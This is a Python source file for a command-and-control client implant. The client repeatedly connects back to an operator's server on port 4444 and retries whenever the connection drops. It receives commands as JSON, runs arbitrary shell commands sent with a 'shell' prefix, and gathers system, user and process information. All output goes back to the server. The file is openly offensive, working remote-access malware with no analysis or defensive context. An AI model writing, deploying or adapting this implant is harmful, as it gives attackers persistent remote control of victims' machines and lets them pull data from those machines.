#!/usr/bin/env python3
"""
C2 Client Implant 
"""

import socket
import json
import subprocess
import os
import platform
import base64
import threading
import time

class C2Client:
    def __init__(self, server_host='localhost', server_port=4444):
        self.server_host = server_host
        self.server_port = server_port
        self.connected = False
        
    def connect_to_server(self):
        """Connect to the C2 server"""
        while True:
            try:
                self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.socket.connect((self.server_host, self.server_port))
                self.connected = True
                print(f"[+] Connected to C2 server at {self.server_host}:{self.server_port}")
                self.communicate()
                
            except Exception as e:
                print(f"[-] Connection failed: {e}. Retrying in 10 seconds...")
                time.sleep(10)
    
    def communicate(self):
        """Main communication loop with C2 server"""
        while self.connected:
            try:
                # Receive command from server
                command_data = self.receive_json()
                if not command_data:
                    break
                    
                # Process command
                response = self.process_command(command_data)
                
                # Send response back
                self.send_json(response)
                
            except Exception as e:
                print(f"[-] Communication error: {e}")
                self.connected = False
                break
    
    def process_command(self, command_data):
        """Process commands from C2 server"""
        cmd_type = command_data.get('type')
        
        if cmd_type == 'command':
            command = command_data.get('command', '')
            return self.execute_command(command)
        elif cmd_type == 'system':
            return {
                'type': 'system',
                'message': f"Received: {command_data.get('message', '')}",
                'timestamp': command_data.get('timestamp')
            }
        else:
            return {
                'type': 'error',
                'message': f"Unknown command type: {cmd_type}"
            }
    
    def execute_command(self, command):
        """Execute system commands"""
        try:
            if command == 'systeminfo':
                output = self.get_system_info()
            elif command == 'whoami':
                output = subprocess.getoutput('whoami')
            elif command == 'pwd':
                output = os.getcwd()
            elif command.startswith('ls'):
                path = command[2:].strip() or '.'
                output = subprocess.getoutput(f'dir "{path}"' if platform.system() == 'Windows' else f'ls -la "{path}"')
            elif command.startswith('shell '):
                cmd = command[6:]
                output = subprocess.getoutput(cmd)
            elif command == 'ps':
                output = subprocess.getoutput('tasklist' if platform.system() == 'Windows' else 'ps aux')
            else:
                output = f"Unknown command: {command}\nType 'help' for available commands"
            
            return {
                'type': 'command_result',
                'command': command,
                'output': output,
                'timestamp': time.time()
            }
            
        except Exception as e:
            return {
                'type': 'error',
                'message': f"Command execution failed: {str(e)}"
            }
    
    def get_system_info(self):
        """Get detailed system information"""
        system_info = f"""
System: {platform.system()} {platform.release()}
Architecture: {platform.architecture()[0]}
Processor: {platform.processor()}
Hostname: {platform.node()}
Current User: {os.getenv('USERNAME') or os.getenv('USER')}
Current Directory: {os.getcwd()}
Python Version: {platform.python_version()}
        """
        return system_info.strip()
    
    def send_json(self, data):
        """Send JSON data to server"""
        try:
            json_data = json.dumps(data).encode('utf-8')
            self.socket.send(len(json_data).to_bytes(4, byteorder='big'))
            self.socket.send(json_data)
        except Exception as e:
            print(f"[-] Send error: {e}")
            self.connected = False
    
    def receive_json(self):
        """Receive JSON data from server"""
        try:
            # Get data length
            length_data = self.socket.recv(4)
            if not length_data:
                return None
                
            data_length = int.from_bytes(length_data, byteorder='big')
            
            # Receive actual data
            chunks = []
            bytes_received = 0
            while bytes_received < data_length:
                chunk = self.socket.recv(min(4096, data_length - bytes_received))
                if not chunk:
                    return None
                chunks.append(chunk)
                bytes_received += len(chunk)
                
            json_data = b''.join(chunks).decode('utf-8')
            return json.loads(json_data)
            
        except Exception as e:
            print(f"[-] Receive error: {e}")
            return None

def main():
    """Main client function"""
    # You can change these to match your server
    SERVER_HOST = 'localhost'  # Change to your server IP
    SERVER_PORT = 4444
    
    client = C2Client(SERVER_HOST, SERVER_PORT)
    client.connect_to_server()

if __name__ == "__main__":
    main()